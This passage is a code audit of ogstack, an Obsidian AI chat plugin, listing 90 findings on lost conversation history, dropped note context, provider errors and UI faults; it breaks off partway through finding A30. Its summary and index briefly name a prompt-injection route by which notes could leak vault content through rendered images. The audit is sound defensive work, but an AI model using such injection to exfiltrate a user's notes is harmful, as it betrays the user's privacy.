# Audit: ogstack plugin (chat memory, note context, correctness, performance, UI/UX)

Date: 2026-11-08 · Scope: `src/` (TypeScript), `styles.css`, build/release files · Method: four read-only code sweeps, merged and deduped, with every P0 and the top P1s re-read against the code. Nothing was run inside Obsidian. Paths below are relative to the repo root.

## Executive summary

**Why multi-turn history gets lost.** The plugin sends the full saved conversation to every provider correctly. The loss happens before that. On every message it re-picks which conversation to use from the note currently open in the editor, not from the chat on screen (A1). If you opened an older chat, chatted in the sidebar while looking at another note, or re-opened the floating bar after switching notes, your follow-up goes into a different (often new, empty) conversation. The model then has no memory of what you were just discussing. Some other paths also damage history: skill and agent instructions are kept only in the open window, so they vanish after a reload or chat switch (A2). Blank replies are saved and may make a Claude conversation fail on every later message (A6). "Compact" can delete the whole history if the summary comes back empty (A7). Stop followed by a quick new message can scramble the stored turns (A9).

**Why note context gets lost.** Plain chat sends at most about 3,200 tokens of notes, whatever the Token budget slider says, and the open note counts toward that. Linked notes that don't fit whole are dropped without any marker, so on a normal-length note the model usually sees the open note only (A3). The note text is captured once, on the first message, and never refreshed, so edits made during a chat are invisible (A4). Notes pulled in with `[[mentions]]` are seen for one reply and then forgotten (A5). Skills lose their note context after a reload, and a skill run on one note keeps feeding that note's context into chats about other notes (A2). The ~50 skills auto-downloaded on first run have no slot for note context, so they never see your notes at all (A11).

**Counts:** 8 P0 · 47 P1 · 35 P2 (90 findings).

**Checked and fine:** every provider receives the full message history in order, with correct roles (Gemini maps roles properly; the CLI providers flatten it into one prompt). Saved chat files round-trip correctly for multi-line text, code blocks, `---` lines, quotes, tool calls and empty content. The tool-call ordering inside one agent run is correct. Streaming text decoding handles split characters. Vault writes by the agent are off by default and enforced in one place. CLI launching has no shell-injection path. Tool outputs are truncated. Streaming updates don't re-render markdown per token. The shipped `main.js` appears in sync with the source, and the version numbers match.

**Top risks beyond the two complaints:** Claude API calls may be blocked outright by a missing browser-access header (A8, needs a one-minute live test). The first-run settings race can erase the API key and makes the welcome screen and the 50-skill download repeat (A33). About 50 third-party skills are silently installed from an unpinned GitHub branch (A48). Prompt-injected notes could leak vault content through rendered images (A49). The agent's write tools accept any path when writes are enabled (A50).

## Index

| ID | Sev | Area | Title |
|---|---|---|---|
| A1 | P0 | history | Sending re-binds the chat to the open note's newest conversation |
| A2 | P0 | history | Skill/agent prompt state lives on the window, not the conversation |
| A3 | P0 | context | Plain chat gets ~3,200 tokens of notes and silently drops linked notes |
| A4 | P0 | context | Note context is frozen at the first message; edits are never seen |
| A5 | P0 | context | `[[mentions]]` are forgotten after one reply and ignored in agent chats |
| A6 | P0 | history | Empty assistant replies are saved and replayed |
| A7 | P0 | history | Compaction can permanently erase history and leaves an invalid turn order |
| A8 | P0 | provider | Claude API calls may be blocked by CORS (needs live check) |
| A9 | P1 | history | Stop doesn't cancel; Stop/double-send races corrupt stored turns |
| A10 | P1 | history | Agent follow-ups lose everything earlier tool calls read |
| A11 | P1 | context | Skills without `{{VAULT_CONTEXT}}` get no note context |
| A12 | P1 | context | Ollama silently truncates the prompt (no `num_ctx`) |
| A13 | P1 | history | Fixed 120 s timeout cuts long replies and discards them |
| A14 | P1 | history | Failed turns leave a dangling message, vanishing error, no retry |
| A15 | P1 | history | No history budgeting; compaction is manual and miscounts |
| A16 | P1 | history | ASK questions hidden in agent chats and after reload |
| A17 | P1 | history | Leaving the sidebar chat mid-reply kills and truncates it |
| A18 | P1 | history | Renaming or deleting a note strands its chats |
| A19 | P1 | history | Chat store never reloads; synced/edited chats get overwritten |
| A20 | P1 | context | Default Scout config fails silently on every skill run |
| A21 | P1 | context | Scout can't rescue dropped notes and hides content it scores low |
| A22 | P1 | context | `$` patterns in notes corrupt the skill prompt |
| A23 | P1 | context | Images/PDFs are read as text into context |
| A24 | P1 | context | Many `[[mention]]` forms silently fail; no size cap or feedback |
| A25 | P1 | performance | Context build reads up to 200 files before budgeting |
| A26 | P1 | history | Sticky agent chat is unusable on non-Claude providers |
| A27 | P1 | ui-ux | Slash-command arguments dropped; popup hijacks Enter |
| A28 | P1 | ui-ux | UI gets stuck in "streaming" with input disabled |
| A29 | P1 | history | A failed save makes the typed message vanish silently |
| A30 | P1 | provider | Silent truncation: 4096 output cap, stop reasons and stream errors ignored |
| A31 | P1 | ui-ux | Nothing shows which notes, model or skill are in play |
| A32 | P1 | security | Notes go to cloud providers with no notice or exclusions |
| A33 | P1 | provider | First-run settings race wipes flags and can erase the API key |
| A34 | P1 | provider | One API key and model shared across all providers |
| A35 | P1 | skills | Inline output can be written into the wrong note |
| A36 | P1 | skills | Auto-insert path reports provider errors as "done" |
| A37 | P1 | skills | Auto-insert skills reject CLI-provider users |
| A38 | P1 | ui-ux | Streaming forces scroll on every token, then flickers |
| A39 | P1 | ui-ux | Escape-to-stop unreachable; focus lost after every reply |
| A40 | P1 | ui-ux | Enter sends mid-IME composition |
| A41 | P1 | ui-ux | Focus is invisible; hidden bar stays focusable |
| A42 | P1 | ui-ux | Sidebar chat forced to ≥360 px (clips controls) |
| A43 | P1 | ui-ux | Output-mode setting ignored; README promises in-note streaming |
| A44 | P1 | ui-ux | "Open in sidebar" doesn't open the chat |
| A45 | P1 | ui-ux | Past-chat management is thin; floating bar has none |
| A46 | P1 | skills | Manage-skills can't see nested (incl. auto-installed) skills |
| A47 | P1 | skills | Import modal: silent overwrite, unbounded scan |
| A48 | P1 | security | First launch silently installs ~50 skills from unpinned GitHub |
| A49 | P1 | security | Prompt-injection exfiltration via rendered images |
| A50 | P1 | security | Agent write tools accept any path |
| A51 | P1 | security | CLI providers bypass the write gate |
| A52 | P1 | provider | CLI provider: exit race, no timeout, can't cancel, stdin crash |
| A53 | P1 | provider | CLI path validator rejects spaces and Windows paths |
| A54 | P1 | skills | YAML parser mis-reads `>-`, `|-` and list comments |
| A55 | P1 | build | Release workflow and docs disagree; changelog claims false |
| A56 | P2 | history | Chat-file delimiter in content splits a message on reload |
| A57 | P2 | history | Empty sessions pile up; one global scratch thread |
| A58 | P2 | performance | Full tool outputs stored inside chat files |
| A59 | P2 | provider | CLI transcript format and Codex output gaps |
| A60 | P2 | context | Only outgoing links are followed |
| A61 | P2 | context | Live editor text and selection are ignored |
| A62 | P2 | context | Relevance scoring formula is weak |
| A63 | P2 | context | Context titles omit paths; framing is minimal |
| A64 | P2 | context | Token estimate is wrong for CJK/emoji |
| A65 | P2 | performance | No prompt caching; agent loop cost grows quadratically |
| A66 | P2 | security | Agent tool allow-list not enforced; inputs unvalidated |
| A67 | P2 | provider | Retry policy is narrow |
| A68 | P2 | provider | Hard-coded, likely stale model defaults |
| A69 | P2 | security | Gemini key in URL query string |
| A70 | P2 | security | API keys stored in plaintext; saved per keystroke |
| A71 | P2 | provider | Stream-parser edge cases, copy-pasted five times |
| A72 | P2 | performance | `search_vault` / `list_notes` scale limits |
| A73 | P2 | performance | Any vault rename reloads all skills |
| A74 | P2 | performance | Startup does too much before layout is ready |
| A75 | P2 | skills | Skill loader edge cases; `innerHTML` with skill names |
| A76 | P2 | provider | Unknown provider value crashes the chat |
| A77 | P2 | ui-ux | Markdown renderer component never loaded/unloaded |
| A78 | P2 | ui-ux | Insert/Append navigates away from what you were reading |
| A79 | P2 | ui-ux | Floating bar geometry and z-index problems |
| A80 | P2 | ui-ux | Global shortcut listener overrides user hotkeys |
| A81 | P2 | ui-ux | Settings validation and wording gaps |
| A82 | P2 | ui-ux | Onboarding copy is inaccurate |
| A83 | P2 | build | Dead code, stale CSS and a 2.7 MB unused data file |
| A84 | P2 | security | Skill sync script disables TLS verification |
| A85 | P2 | ui-ux | Accessibility semantics, reduced motion, hit targets |
| A86 | P2 | ui-ux | Background streaming feedback is thin |
| A87 | P2 | ui-ux | Native `confirm()` and inconsistent error text |
| A88 | P2 | build | README, AGENTS.md and UI docs out of date |
| A89 | P2 | build | Build/config hygiene |
| A90 | P2 | build | Test coverage misses every P0 path |

---

## P0

### A1 · P0 · Sending re-binds the chat to the open note's newest conversation
- **Area:** history, context
- **What's wrong:** every send (and every skill run) re-resolves the conversation from the note open in the editor and takes that note's most recently updated session, overriding the session shown on screen. The sidebar deliberately opts out of note-following and selects a session itself, but send overrides it anyway. Re-opening the hidden floating bar keeps showing the old note's chat, because it only re-syncs while visible.
- **Failure scenarios:**
  - Sidebar: open an older chat S1 for note A while a newer S2 exists, then type a follow-up. It's stored in S2, the pane jumps to S2, and S1's history is never sent.
  - Sidebar: chatting about note A, you click note B in the editor, then ask a follow-up. It goes into B's newest chat (or a new empty one) with B's note context. A's thread stops and the model has no memory of it.
  - Floating bar: hide it on note A, open note B, press the hotkey. The bar still shows A's chat. Your follow-up is silently stored in B's chat.
  - Sidebar "+" with no note open creates a chat with an empty note path. The bar's no-note constant is `__ogstack_scratch__`, so the first send goes to a different scratch chat and the new one is orphaned.
- **Evidence:** `src/bar-chat.ts:1163-1164` (`handleSend` → `ensureSession(activeFile)`), `:478-491` (always `getSessionsForNote(path)[0]`), `:405` (runSkill), `:200-205` (`show()` doesn't re-sync), `:494` (leaf-change ignored while hidden); `src/sidebar-view.ts:180,187,193-196`; `src/chat-store.ts:35,75-79`. Sweeps: H1, H2, C1, C25, U1, U23.
- **Fix direction:** bind each window to an explicit session id. Call `ensureSession` only when none is set, or in follow-the-note mode on note change. Re-sync in `show()`. Use one shared scratch constant.
- **Confidence:** confirmed by reading. Needs a live check only for what `getActiveFile()` returns while the sidebar has focus. If it returns null, sidebar sends go to the scratch chat instead, which is worse.

### A2 · P0 · Skill/agent prompt state lives on the window, not the conversation
- **Area:** history, context, skills
- **What's wrong:** the assembled system prompt, the active skill, and the note it was built for are fields on the chat window. They are reset by session switch, "New chat" and reload. They are *not* reset when the window switches session via note change. Only the agent skill's name is persisted. The ASK-answer and sticky-agent paths reuse whatever is in the field. Once any skill has run, the free-chat rebuild is disabled for that window.
- **Failure scenarios:**
  - Run an agent skill, restart Obsidian (or open the chat from the sidebar), send a follow-up. The agent runs with an **empty system prompt**: no skill instructions, no note content. The CLI agent path does the same.
  - A non-agent skill chat after reload falls back to the generic chat prompt, because the skill name isn't stored.
  - Run `/research` on note A in the floating bar, click note B, ask a question. B's chat is answered with A's skill prompt and A's notes.
  - No-note chat after restart: the prompt is never rebuilt, so an empty system prompt is sent (the `??` fallback can't catch `""`).
  - A skill that fails early (no key, context error) still sets the active skill, so later free chat sends a stale or empty prompt.
  - The floating bar and the sidebar hold separate prompt state for the same stored chat.
- **Evidence:** `src/bar-chat.ts:110-116` (fields), `:224-234`, `:1075-1084` (resets), `:478-504` (no reset on switch), `:391` (skill set before checks), `:539` (`??` on `""`), `:621` (agent uses field), `:1171-1182` (sticky path, comment admits staleness), `:1189-1195` (rebuild gated on `!currentSkill`), `:1004-1010`; `src/chat-store.ts:21-32`. Sweeps: H3, H21, C2, C3, C20.
- **Fix direction:** persist `skillName`/`agentSkillName` and the bound note on the session. Rebuild (or cache keyed by session + note + note mtime) the system prompt on every send from persisted state. Never trust window fields.
- **Confidence:** confirmed by reading.

### A3 · P0 · Plain chat gets ~3,200 tokens of notes and silently drops linked notes
- **Area:** context
- **What's wrong:** free chat builds context with `min(maxTokens, 4000)` × 0.8 = 3,200 tokens (~12.8k chars), whatever the Token budget slider says (default 6000, max 16000). The open note counts inside it. Linked notes are whole-file-or-nothing (`if (tokens > remaining) continue`). If the open note alone exceeds the budget, no linked notes are added and the open note is sent uncapped. The model is never told anything was omitted.
- **Failure scenario:** a 2,500-token open note leaves 700 tokens, so every linked note over ~2.8k chars is dropped. A 4,000-token open note gets zero linked notes. A high-scoring 5k-token note is skipped while a low-score 100-token stub is included. The user asks about a linked note and the model says it doesn't know. Skills use the real budget, so `/research` and plain chat behave differently with no hint.
- **Evidence:** `src/bar-chat.ts:1215`; `src/context-builder.ts:50,55-62,117,132,153-177`; `src/settings.ts:46` (default 6000). Sweeps: C7, C8.
- **Fix direction:** honour the slider for chat (or add a separate chat budget). Truncate notes with a marker instead of dropping them, cap the open note, and add an `<omitted-notes>` list so the model can say what it lacks.
- **Confidence:** confirmed by reading.

### A4 · P0 · Note context is frozen at the first message; edits are never seen
- **Area:** context
- **What's wrong:** the free-chat system prompt is rebuilt only on the first message of a session or when the note *path* changes. There is no modify listener and no mtime check. Skill prompts and sticky-agent prompts are snapshotted once per run.
- **Failure scenario:** chat about note A, apply the model's suggestion or edit A yourself, then ask "check it again". The model still sees the old text, and links added since are not followed. A reload refreshes it only because the window is new.
- **Evidence:** `src/bar-chat.ts:1189-1195`, `:1177-1181`, `:431`. No `vault.on("modify")` in context code. Sweeps: C4, H24.
- **Fix direction:** rebuild per turn (it is re-sent every turn anyway), or keep a cheap staleness key (active-note mtime + link signature) and rebuild when it changes.
- **Confidence:** confirmed by reading.

### A5 · P0 · `[[mentions]]` are forgotten after one reply and ignored in agent chats
- **Area:** context, history
- **What's wrong:** mentioned-note content is appended to a local, one-turn system prompt and never stored. History keeps only the literal `[[Name]]`. The sticky-agent path returns before mentions are resolved at all.
- **Failure scenario:** "compare [[Pricing]] with this note" gets a good answer. "What about the second tier?" gets "I can't see that note". In an agent chat, `[[Pricing]]` is never loaded even on the first turn.
- **Evidence:** `src/bar-chat.ts:1197-1207`, `:1004-1010` (ASK path), `:1171-1183` (agent path skips). Sweeps: H7, C5, C15 (agent part).
- **Fix direction:** keep a per-session set of mentioned paths and re-inject them, fresh, every turn (within budget). Resolve mentions on the agent path too.
- **Confidence:** confirmed by reading.

### A6 · P0 · Empty assistant replies are saved and replayed
- **Area:** history, provider
- **What's wrong:** the turn finaliser saves whatever was streamed, including `""`. The agent path saves its joined text even when empty (tool-only turn, round limit, error, stop). History replay doesn't filter empties.
- **How empties arise:** Stop before the first token; a stream that ends early because Claude's in-stream `error` events (e.g. `overloaded_error`) are ignored; a model returning nothing; the A9 race; an agent hitting the round limit.
- **Failure scenario:** after one empty reply, every later request in that chat sends `{role:"assistant", content:""}`. The Anthropic API is expected to reject that with HTTP 400 on every turn, so the chat is dead until deleted or compacted. Gemini may also reject an empty part.
- **Evidence:** `src/bar-chat.ts:690-697`, `:673-678`, `:1405`; `src/providers/claude.ts:225-227,277-283`; `src/agent-loop.ts:58-60`. Sweeps: H4, U6, C16 (side note), X7 (error events).
- **Fix direction:** don't persist empty assistant turns, or persist them with a flag and skip them on replay. Treat a stream `error` event or a missing `message_stop` as an error.
- **Confidence:** persistence and replay confirmed by reading. **Needs live check:** whether Anthropic/Gemini reject the empty content in this exact form.

### A7 · P0 · Compaction can permanently erase history and leaves an invalid turn order
- **Area:** history
- **What's wrong:** compaction overwrites the chat file with `[assistant(summary), last 2 messages]` without checking that the summary has content. There's no backup, no undo and no length cap on what it sends. Tool results are reduced to 200-char lines. On failure, the input stays disabled.
- **Failure scenario:** the provider returns nothing (ignored stream error, CLI empty output). The chat is replaced by "**[Earlier conversation, compacted]**" plus the last two messages, and all earlier context is gone from disk. Otherwise the stored chat now starts with an assistant turn, which Anthropic/Gemini may reject on the next send. A very long chat can exceed the compaction model's window, so compaction fails exactly when it's needed. "Compact" silently does nothing under 4 messages.
- **Evidence:** `src/bar-chat.ts:1539-1586` (no empty check `:1572-1579`, catch leaves state at `:1583-1585`, `<4` return `:1541`), `:1407` (pads only if *all* are assistant); `src/chat-store.ts:149-156`. Sweeps: H6, X18, U27, U4 (part).
- **Fix direction:** refuse to replace on an empty or too-short summary. Keep the pre-compaction file as a backup. Store the summary as a user-role context turn or prepend a synthetic user turn. Reset state in `finally`.
- **Confidence:** data-loss path confirmed by reading. **Needs live check:** provider rejection of an assistant-first history.

### A8 · P0 · Claude API calls may be blocked by CORS (needs live check)
- **Area:** provider
- **What's wrong:** Claude requests use renderer `fetch` with only `x-api-key` and `anthropic-version`. Anthropic accepts browser-origin calls only with `anthropic-dangerous-direct-browser-access: true`, and the header appears nowhere in the source or the built `main.js`.
- **Failure scenario:** if Obsidian's renderer enforces CORS here, every call with the default provider (and the whole agent loop) fails before reaching the model.
- **Evidence:** `src/providers/claude.ts:60-66,190-196,214-220`; `src/settings.ts:42` (default `claude`). Sweeps: X1 (also noted in H "could not verify").
- **Fix direction:** test once with a real key. If blocked, add the header (and consider a non-streaming `requestUrl` fallback). Check x.ai the same way.
- **Confidence:** **needs live check.** If the owner already chats successfully on the Claude API provider, this finding is false and should be dropped.

---

## P1

### A9 · P1 · Stop doesn't cancel; Stop/double-send races corrupt stored turns
- **Area:** history, provider
- **What's wrong:** the abort signal never reaches any provider (`LLMRequest` has no `signal`). Stop only flags the loop, which notices on the next token, and immediately re-enables input. Streaming buffers are shared window fields. Send is guarded only by `state === "streaming"`, which flips after several awaits (session, full context build, mentions, save).
- **Failure scenario:** press Stop while waiting for the first token, then send again. The old loop wakes and saves the new turn's partial buffer (or `""`) as an assistant message. The stored order becomes `[user1, user2, assistant(""), assistant(...)]` and the new bubble stops updating. Two quick Enters during the context build run two concurrent streams on one chat. After Stop, the provider keeps generating and billing, and the HTTP body is never cancelled.
- **Evidence:** `src/providers/provider-interface.ts:14-19`; `src/bar-chat.ts:108-109,519-563,1144,1377-1381`; `src/providers/openai.ts:83-86` (no `reader.cancel()`). Sweeps: H5, H19, U6, X4.
- **Fix direction:** add `signal` to `LLMRequest` and thread it into all providers. Keep per-turn buffers local. Add a per-session in-flight lock at the top of `handleSend`. Keep "streaming" until the loop actually exits.
- **Confidence:** confirmed by reading; timing-dependent.

### A10 · P1 · Agent follow-ups lose everything earlier tool calls read
- **Area:** history, context
- **What's wrong:** prior turns are replayed as plain text only. Persisted `toolCalls` (with ids) are never turned back into tool_use/tool_result blocks. Text from multiple rounds is concatenated without separators.
- **Failure scenario:** the agent reads 10 notes and answers. "What did note 7 say?" gets either a re-read or a hallucination.
- **Evidence:** `src/bar-chat.ts:623,634-635,673`; `src/agent-loop.ts:57-61`; `src/chat-store.ts:14-19`. Sweeps: H8, C16.
- **Fix direction:** rebuild tool blocks from stored `toolCalls` (truncated), or inject a "notes already read: …" line.
- **Confidence:** confirmed by reading.

### A11 · P1 · Skills without `{{VAULT_CONTEXT}}` get no note context
- **Area:** context, skills
- **What's wrong:** skill prompts get context only by replacing the placeholder. If it's absent, the context is built and Scout is called (cost), but nothing is sent. None of the ~50 auto-installed gstack skills has the placeholder. Only the first occurrence is replaced.
- **Failure scenario:** run any imported/community skill on a note. The model sees none of your notes.
- **Evidence:** `src/bar-chat.ts:431`; `src/skill-runner.ts:73-77` (console warning only). Sweeps: C12, X12 (part).
- **Fix direction:** if the placeholder is missing, append the context block.
- **Confidence:** confirmed by reading.

### A12 · P1 · Ollama silently truncates the prompt (no `num_ctx`)
- **Area:** context, provider
- **What's wrong:** no `options.num_ctx` is sent. Ollama's default window is small (2–4k tokens), while system prompt plus context is often larger. Ollama `{"error": …}` lines are ignored, so they produce a blank reply.
- **Failure scenario:** Ollama users get answers that ignore the notes and earlier turns, with no error. "Model not pulled" shows as an empty reply.
- **Evidence:** `src/providers/ollama.ts:17-26,62-70`. Sweeps: H15, X19.
- **Fix direction:** send `num_ctx` sized to the estimate, and surface error lines.
- **Confidence:** missing option confirmed; truncation behaviour **needs live check**.

### A13 · P1 · Fixed 120 s timeout cuts long replies and discards them
- **Area:** history, provider
- **What's wrong:** a single wall-clock timer covers the whole stream, not idle time. An abort during body read surfaces as `AbortError`, and the bubble is emptied with nothing saved. Retries share the same budget. CLI providers have no timeout at all.
- **Failure scenario:** a slow Ollama model or a long answer streams for 150 s, then vanishes with "Timed out after 120s.". In the skill runner the hint is "try a smaller token budget".
- **Evidence:** `src/providers/claude.ts:51,210`; `openai.ts:9`; `grok.ts:9`; `gemini.ts:9`; `ollama.ts:10`; `src/bar-chat.ts:553-560,1717`. Sweeps: H12, X8.
- **Fix direction:** idle timeout reset per chunk plus a generous total cap. Persist partial text with an error marker.
- **Confidence:** confirmed by reading.

### A14 · P1 · Failed turns leave a dangling message, vanishing error, no retry
- **Area:** history, ui-ux
- **What's wrong:** the user message is saved before the call. On error, nothing assistant-side is saved, partial text is discarded, and the error bubble disappears on the next re-render. Retrying leaves two consecutive user turns. Raw `Provider error 400: {json}` text is shown. There's no Retry, Regenerate or Edit.
- **Failure scenario:** a reply fails at 90%, the text is gone, and the user must retype. Some providers may reject or mis-handle back-to-back user turns.
- **Evidence:** `src/bar-chat.ts:1205,553-560,506-510,811-826,1724`. Sweeps: H13, U14.
- **Fix direction:** persist an error placeholder (skipped on replay) or roll back the user message. Add Retry/Regenerate, and map status codes to plain language.
- **Confidence:** confirmed by reading.

### A15 · P1 · No history budgeting; compaction is manual and miscounts
- **Area:** history, performance
- **What's wrong:** the whole session is sent every turn. The compaction prompt is shown only after non-agent turns. The estimate counts message text only (no system prompt, context, mentions or tool output) at 0.25 tokens/char. Nothing happens automatically.
- **Failure scenario:** a long chat eventually returns a context-length 4xx ("Provider error 400"), and the chat is stuck.
- **Evidence:** `src/bar-chat.ts:1405,705,1515-1521`; agent path `:673-680` never prompts. Sweeps: H14, C23 (part).
- **Fix direction:** budget history to the model window (drop or summarize the oldest turns automatically), and count the system prompt.
- **Confidence:** confirmed by reading.

### A16 · P1 · ASK questions hidden in agent chats and after reload
- **Area:** history, ui-ux
- **What's wrong:** the question text is always stripped from the bubble, and the answer widget is shown only when the in-memory state is `waiting-ask`. Agent turns always end in `done`. Session switch and restart reset the state to `idle`. ASK answers are always sent via plain streaming, so a sticky agent chat silently loses its tools. Partial `<ASK>{…` text shows while streaming.
- **Failure scenario:** the agent asks "Which year?". The user sees an incomplete (or empty) bubble with no way to answer. After a restart, any pending question disappears.
- **Evidence:** `src/bar-chat.ts:679,767,785,231,1010,790-794`. Sweeps: H9, H10, U9.
- **Fix direction:** derive the "waiting for answer" state from the last stored message. Route ASK answers through the same dispatcher as send. Hide partial tags while streaming.
- **Confidence:** confirmed by reading.

### A17 · P1 · Leaving the sidebar chat mid-reply kills and truncates it
- **Area:** history
- **What's wrong:** the back arrow re-renders the view, which destroys the embedded chat and aborts it. The partial reply is saved as if complete, with no "(stopped)" marker. The same happens on plugin unload.
- **Failure scenario:** glance at the chat list while a long answer streams, and the answer is truncated permanently.
- **Evidence:** `src/sidebar-view.ts:181-184,68-73`; `src/bar-chat.ts:244-245,544,697`; `src/main.ts:219-222`. Sweep: H11.
- **Fix direction:** let the turn finish in the background, or mark truncated messages.
- **Confidence:** confirmed by reading.

### A18 · P1 · Renaming or deleting a note strands its chats
- **Area:** history
- **What's wrong:** sessions are matched by note path, frozen at creation. There is no rename/delete handler for chats.
- **Failure scenario:** rename "Idea" to "Product Idea". The next chat starts empty, and the old one is only findable under the old title in the sidebar. Deleted notes leave orphan chats forever.
- **Evidence:** `src/chat-store.ts:75-79,85-92`; no chat-related `vault.on` in `main.ts`/`bar-chat.ts`. Sweep: H16.
- **Fix direction:** update `notePath`/`noteTitle` on vault rename, and offer cleanup on delete.
- **Confidence:** confirmed by reading.

### A19 · P1 · Chat store never reloads; synced/edited chats get overwritten
- **Area:** history
- **What's wrong:** chats are read once at load and every write serializes the in-memory copy. There's no watcher and no per-session write queue. Duplicate-id files (sync conflict copies) both load, but lookups disagree.
- **Failure scenario:** a chat continued on another device syncs in. The next message on this device rewrites the file from stale memory, deleting the remote turns.
- **Evidence:** `src/chat-store.ts:54-58,185-214,223-228,203-209`. Sweep: H17.
- **Fix direction:** watch `_agent/chats`, compare mtime before writing, and queue writes per session.
- **Confidence:** confirmed by reading.

### A20 · P1 · Default Scout config fails silently on every skill run
- **Area:** context, provider, performance
- **What's wrong:** the defaults are Scout on, provider "inherit", model `gemini-2.0-flash-lite`. With the default Claude provider (or any non-Gemini one), the Gemini model name is sent to that provider, the call fails, and the error is swallowed. The 8 s race never cancels the request, so a late rejection is unhandled. CLI users spawn an extra process per run.
- **Failure scenario:** each skill run pays a failing request and up to 8 s of delay, and the advertised relevance scoring never happens. No notice.
- **Evidence:** `src/settings.ts:48-51`; `src/providers/provider-interface.ts:45-58`; `src/context-scout.ts:55-62`. Sweeps: C6, X11, C21.
- **Fix direction:** pick a scout model per provider (or keep Scout off unless configured), cancel on timeout, show a one-time notice on failure.
- **Confidence:** confirmed by reading. Downgraded from P0 (C6) because the fallback equals "Scout off": wasted cost and latency, not wrong answers.

### A21 · P1 · Scout can't rescue dropped notes and hides content it scores low
- **Area:** context
- **What's wrong:** Scout runs after budgeting. Notes already dropped get "[no preview]" and are never re-added even at score 1.0. Included notes scored <0.5 (from a 200-char preview) are reduced to a one-line annotation, and the freed budget isn't reused. Scores are matched on the exact path string.
- **Failure scenario:** a note whose first 200 chars are frontmatter scores low, and its body disappears from context.
- **Evidence:** `src/context-scout.ts:31,98-110`; `src/context-builder.ts:164-167`. Sweep: C9.
- **Fix direction:** score candidates before the budget fill, then fill by final score. Hide content only when the budget requires it.
- **Confidence:** confirmed by reading.

### A22 · P1 · `$` patterns in notes corrupt the skill prompt
- **Area:** context, skills
- **What's wrong:** `systemPrompt.replace("{{VAULT_CONTEXT}}", vaultStr)` uses a string replacement, so `$$`, `$&`, `` $` ``, `$'` in note text are interpreted.
- **Failure scenario:** LaTeX `$$…$$` collapses to `$…$`. A note containing `$'` splices the rest of the prompt into the middle of the note. Wrong answers, no error.
- **Evidence:** `src/bar-chat.ts:431`; `src/skill-runner.ts:77`. Sweeps: C11, X6.
- **Fix direction:** use a function replacer `() => vaultStr`.
- **Confidence:** confirmed by reading.

### A23 · P1 · Images/PDFs are read as text into context
- **Area:** context, performance
- **What's wrong:** link discovery accepts any resolved file (no extension filter). Attachments use up the 200-node cap and are read with `cachedRead`, and if the garbage fits the budget it's sent.
- **Failure scenario:** a note with 30 embedded images spends 30 slots on them and can send binary junk. A 20 MB PDF is read into memory.
- **Evidence:** `src/context-builder.ts:85-91,121-123`. Sweep: C10.
- **Fix direction:** restrict to `.md` (optionally canvas/txt).
- **Confidence:** confirmed by reading.

### A24 · P1 · Many `[[mention]]` forms silently fail; no size cap or feedback
- **Area:** context
- **What's wrong:** lookup is by basename only. `[[Note#Heading]]`, `[[Note#^block]]` and `[[folder/Note]]` never match. Duplicate basenames resolve to an arbitrary file. Unresolved mentions are skipped silently. There's no size cap, so a mention bypasses the token budget. The title attribute is unescaped. Every mention scans all files.
- **Failure scenario:** "@[[Spec#Risks]] summarize" sends nothing for Spec, and the model may invent its contents.
- **Evidence:** `src/mention-resolver.ts:6,21-30`. Sweep: C15.
- **Fix direction:** resolve with `metadataCache.getFirstLinkpathDest`, strip `#…`, enforce a budget, and show unresolved mentions in the UI.
- **Confidence:** confirmed by reading.

### A25 · P1 · Context build reads up to 200 files before budgeting
- **Area:** performance, context
- **What's wrong:** all candidates (≤200) are read in parallel before the budget filter. The cap counts discovery order, not score. The "context capped at 200 notes" notice fires on every build for hub notes.
- **Failure scenario:** first message on a hub note stalls while hundreds of MB are read, plus repeated notices.
- **Evidence:** `src/context-builder.ts:91-95,109-111,121-123`. Sweeps: C17, X29 (part).
- **Fix direction:** sort by score, read lazily in order and stop at the budget, and check `stat.size` first.
- **Confidence:** confirmed by reading.

### A26 · P1 · Sticky agent chat is unusable on non-Claude providers
- **Area:** history, provider
- **What's wrong:** on a non-agent provider, `runAgentTurn` shows an error after the user message is already saved, so every follow-up hits the same wall. `gemini-cli` is excluded although it is an agent. The skill-runner path ignores `agent:` entirely.
- **Failure scenario:** switch provider to OpenAI in an agent chat, and the history fills with unanswered messages until "+ New chat".
- **Evidence:** `src/bar-chat.ts:585-595,1171-1182`; `src/skill-runner.ts:44-100`. Sweeps: H22, X26.
- **Fix direction:** fall back to plain chat for that turn (or clear stickiness with a notice). Include `gemini-cli`.
- **Confidence:** confirmed by reading.

### A27 · P1 · Slash-command arguments dropped; popup hijacks Enter
- **Area:** ui-ux, history
- **What's wrong:** `/skill rest of text` runs the skill with the rest discarded, and only `/name` is stored. The suggestion popup opens for `/` anywhere and Enter applies the highlighted entry instead of sending.
- **Failure scenario:** `/research on pricing` ignores "on pricing". Typing "see /" then Enter swaps in a skill name.
- **Evidence:** `src/bar-chat.ts:1147-1156,447,622,1237-1243,1264-1274`. Sweeps: H20, U18.
- **Fix direction:** pass the remainder as the skill's user message and store the full text. Limit the popup to line start, and accept with Tab/arrow.
- **Confidence:** confirmed by reading.

### A28 · P1 · UI gets stuck in "streaming" with input disabled
- **Area:** ui-ux
- **What's wrong:** any non-error status line sets state "streaming". It is never reset after `runSkill` early returns, `setDone()` (which only calls `show()`), or compaction failure. Stop then aborts nothing.
- **Failure scenario:** run an auto-insert skill from the palette. The bar stays open with stacked status lines and a disabled input until the user finds the Stop square.
- **Evidence:** `src/bar-chat.ts:1391-1396,379,418-421,438-441,1583-1585,1362`. Sweeps: U4, H21.
- **Fix direction:** use a separate "busy" state reset in `finally`, and make `setDone` set "done".
- **Confidence:** confirmed by reading.

### A29 · P1 · A failed save makes the typed message vanish silently
- **Area:** history
- **What's wrong:** the input is cleared before the session/save awaits, which have no try/catch. `handleSend` is fire-and-forget, so failures are unhandled rejections.
- **Failure scenario:** a disk/adapter error loses the typed text with no message.
- **Evidence:** `src/bar-chat.ts:1159-1164,1205,1124,1249`; `src/chat-store.ts:116-118`. Sweep: H18.
- **Fix direction:** wrap the send, restore the input on error, and show a Notice.
- **Confidence:** confirmed by reading.

### A30 · P1 · Silent truncation: 4096 output cap, stop reasons and stream errors ignored
- **Area:** provider
- **What's wrong:** Claude `max_tokens: 4096` is hard-coded (skills advertise 6000, which only budgets input). `stop_reason`/`finish_reason` and in-stream `error` events are ignored in all parsers. In the agent loop, a stream without `message_stop` looks like a clean finish, and a tool call cut mid-JSON becomes `input={}`.
- **Failure scenario:** a long campaign/outline stops mid-sentence and is saved as complete. An overloaded stream ends early and looks finished.
